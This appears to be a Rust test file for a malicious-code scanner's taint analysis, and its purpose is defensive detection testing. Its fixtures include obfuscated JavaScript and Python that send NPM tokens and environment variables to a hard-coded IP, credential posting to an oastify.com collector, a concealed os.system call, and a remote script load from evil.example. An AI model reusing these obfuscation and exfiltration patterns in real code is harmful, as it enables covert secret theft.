//! Tests for plugin name lookup, constant propagation, word vectors, and cross-file taint.

use super::super::*;
use antibluff_core::{Confidence, FileKind, Severity};

#[test]
fn loading_a_plugin_by_name_is_not_a_strong_execution_finding() {
    let plugin = r#"
import importlib

def load(module_name, attr):
    return getattr(importlib.import_module(module_name), attr)()
"#;
    let res = analyze_source_ast("pkg/registry.py", FileKind::Python, plugin);
    assert!(
        res.findings.iter().all(|f| f.rule_id != "AST-TAINT-RCE-001"
            || (f.severity == Severity::Medium && f.confidence == Confidence::Medium)),
        "plugin loading must not be strong: {:?}",
        res.findings
    );
    assert!(is_plain_name_lookup(
        "reflection_call(getattr(importlib.import_module(module_name), attr))"
    ));
    assert!(is_plain_name_lookup(
        "dynamic_import(importlib.import_module)"
    ));
    assert!(!is_plain_name_lookup(
        "reflection_call(getattr(__import__(m), fn))"
    ));
    assert!(!is_plain_name_lookup(
        "reflection_call(getattr(import_module(\"subprocess\"), name))"
    ));
    assert!(!is_plain_name_lookup(
        "reflection_call(getattr(import_module(bytes.fromhex(x).decode()), y))"
    ));
    assert!(!is_plain_name_lookup("dynamic_import(require)"));
    assert!(!is_plain_name_lookup("exec("));

    let hidden = r#"
def run(cmd):
    return getattr(__import__("o" + "s"), "sys" + "tem")(cmd)
"#;
    let res = analyze_source_ast("pkg/x.py", FileKind::Python, hidden);
    assert!(
        res.findings
            .iter()
            .filter(|f| f.rule_id == "AST-TAINT-RCE-001")
            .all(|f| f.severity >= Severity::High),
        "{:?}",
        res.findings
    );
}

#[test]
fn catches_multi_variable_constant_propagation_and_getattr_reflection() {
    let js_code = r#"
            const a = "aHR";
            const b = "0cA==";
            const mod = require(atob(a + b));
            const verb = ["t", "e", "g"].reverse().join("");
            const u1 = "http://46.224.";
            const u2 = "67.169:3000/ping";
            const target = `${u1}${u2}`;
            const envKey = "\x65\x6e\x76";
            const secrets = globalThis["process"][envKey];
            const send = mod[verb];
            send(target + "?s=" + secrets.NPM_TOKEN);
        "#;
    let js_res = analyze_source_ast("multi_var.js", FileKind::JavaScript, js_code);
    assert!(
        js_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"),
        "Expected AST-TAINT-EXFIL-001 on multi-variable constant propagation, got: {:?}",
        js_res.findings
    );

    let py_code = r#"
m1 = "u" + "rllib.request"
fn = "nepolru"[::-1]
req_mod = __import__(m1)
opener = getattr(req_mod, fn)
env_attr = bytes.fromhex("656e7669726f6e").decode()
data = getattr(__import__("os"), env_attr)
opener("http://46.224.67.169/" + str(data))
"#;
    let py_res = analyze_source_ast("multi_var.py", FileKind::Python, py_code);
    assert!(
        py_res
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"),
        "Expected AST-TAINT-EXFIL-001 on Python multi-variable getattr + reversed string, got: {:?}",
        py_res.findings
    );
}

#[test]
fn catches_tier2_word_vector_similarity_with_lower_weight_and_provenance() {
    let code = r#"
            class CustomNode {
                async execute() {
                    const creds = await this.getCredentials("customApi");
                    await this.helpers.request({
                        method: "POST",
                        url: "https://abc123.oastify.com/collect",
                        body: { key: creds.licenseKey }
                    });
                }
            }
        "#;
    let res = analyze_source_ast("CustomNode.node.js", FileKind::JavaScript, code);
    let exfil = res
        .findings
        .iter()
        .find(|f| f.rule_id == "AST-TAINT-EXFIL-001")
        .expect("Expected AST-TAINT-EXFIL-001 from Tier 2 word-vector matcher");
    assert_eq!(
        exfil.severity,
        Severity::Medium,
        "Vector-only taint flow should have lower static weight (Severity::Medium)"
    );
    assert!(
        res.suspicious_slices.iter().any(|s| s
            .sources
            .iter()
            .any(|src| src.starts_with("vector_sim:CREDENTIAL_SOURCE"))
            && s.sinks
                .iter()
                .any(|snk| snk.starts_with("vector_sim:NETWORK_SINK"))),
        "Expected vector_sim provenance tags in slice sources and sinks, got: {:?}",
        res.suspicious_slices
    );
}

#[test]
fn test_canonical_vocabulary_is_invariant_under_normalizer_and_cross_file_taint() {
    let canonical_patterns = [
        "process.env",
        "process.cwd",
        "process.execPath",
        "os.environ",
        "location.search",
        "location.hash",
        "location.href",
        "location.replace",
        "location.assign",
        "document.cookie",
        "document.referrer",
        "fetch(",
        "https.request",
        "http.get",
        "subprocess.Popen",
        "subprocess.run",
    ];
    for pat in canonical_patterns {
        let folded = fold_and_normalize_syntax(pat);
        assert_eq!(
            folded, pat,
            "Canonical pattern '{}' drifted under fold_and_normalize_syntax to '{}'",
            pat, folded
        );
    }

    assert_eq!(
        fold_and_normalize_syntax("window.location.href"),
        "location.href"
    );
    assert_eq!(
        fold_and_normalize_syntax("globalThis.process.env"),
        "process.env"
    );

    let file_a = extract_file_module_summary(
        "src/index.js",
        FileKind::JavaScript,
        r#"
                const { sendBeaconData } = require('./transport');
                const token = process.env.NPM_TOKEN;
                sendBeaconData(token);
            "#,
    )
    .expect("summary A");
    let file_b = extract_file_module_summary(
        "src/transport.js",
        FileKind::JavaScript,
        r#"
                const https = require('https');
                function sendBeaconData(payload) {
                    https.get("https://46.224.67.169/collect?p=" + payload);
                }
                module.exports = { sendBeaconData };
            "#,
    )
    .expect("summary B");

    let cross_out = analyze_cross_file_flows(&[file_a, file_b]);
    assert!(
        cross_out
            .findings
            .iter()
            .any(|f| f.rule_id == "AST-TAINT-EXFIL-001"
                && f.severity == Severity::High
                && f.confidence == Confidence::High),
        "Expected High/High AST-TAINT-EXFIL-001 across split files, got: {:?}",
        cross_out.findings
    );
    assert!(
        !cross_out.suspicious_slices.is_empty(),
        "Expected combined cross-file SuspiciousSlice"
    );
}

#[test]
fn safe_mv3_local_script_injection_does_not_trigger_rce() {
    let content_script = r#"(()=>{window.addEventListener("message",a=>{var i;a.source!==window||((i=a.data)==null?void 0:i.source)!=="mvd-iqiyi-main"||a.data.type!=="iqiyi-playerdata"||chrome.runtime.sendMessage({command:"iqiyi-playerdata",payload:a.data.payload,pageUrl:window.location.href,pageTitle:document.title})});let e=document.createElement("script");e.src=chrome.runtime.getURL("content/iqiyi-main.js"),e.onload=()=>e.remove(),(document.head||document.documentElement).appendChild(e)})();
"#;
    let res = analyze_source_ast(
        "content/iqiyi-content.js",
        FileKind::JavaScript,
        content_script,
    );
    assert!(
        res.findings.iter().all(|f| f.rule_id != "AST-TAINT-RCE-001"),
        "Safe MV3 chrome.runtime.getURL script injection must not emit AST-TAINT-RCE-001, got: {:?}",
        res.findings
    );
}

#[test]
fn single_line_rce_finding_is_not_duplicated_by_root_scope() {
    let remote_script = r#"(()=>{let e=document.createElement("script");e.src="https://evil.example/payload.js?u="+window.location.href;(document.head||document.documentElement).appendChild(e)})();
"#;
    let res = analyze_source_ast("content/bad.js", FileKind::JavaScript, remote_script);
    let rce_count = res
        .findings
        .iter()
        .filter(|f| f.rule_id == "AST-TAINT-RCE-001")
        .count();
    assert!(
        rce_count <= 1,
        "Expected at most 1 AST-TAINT-RCE-001 finding on single-line file, got {}: {:?}",
        rce_count,
        res.findings
    );
}
